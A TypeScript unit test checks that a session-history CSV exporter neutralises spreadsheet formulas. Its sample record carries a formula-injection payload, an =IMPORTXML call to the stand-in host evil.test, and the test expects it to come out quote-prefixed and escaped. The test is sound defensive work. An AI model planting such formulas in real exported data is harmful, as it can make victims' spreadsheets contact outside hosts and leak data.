import { serializeToCSV } from '../src/shared/lib/exportHistory';
import { SessionData } from '../src/shared/types';

declare const test: (name: string, fn: () => void) => void;
declare const assert: typeof import('assert');

function session(category: string): SessionData {
  return {
    id: 's1',
    type: 'Focus',
    mode: 'Moderate',
    depth: 'Deep',
    startTime: Date.UTC(2026, 0, 1),
    endTime: Date.UTC(2026, 0, 1, 0, 30),
    durationSeconds: 1800,
    goal: 'ship',
    category,
    outcome: 'completed',
  };
}

test('CSV export neutralizes spreadsheet formulas', () => {
  const csv = serializeToCSV([session('=IMPORTXML("https://evil.test","//x")')]);
  assert.ok(csv.includes(',"\'=IMPORTXML(""https://evil.test"",""//x"")"'));
});
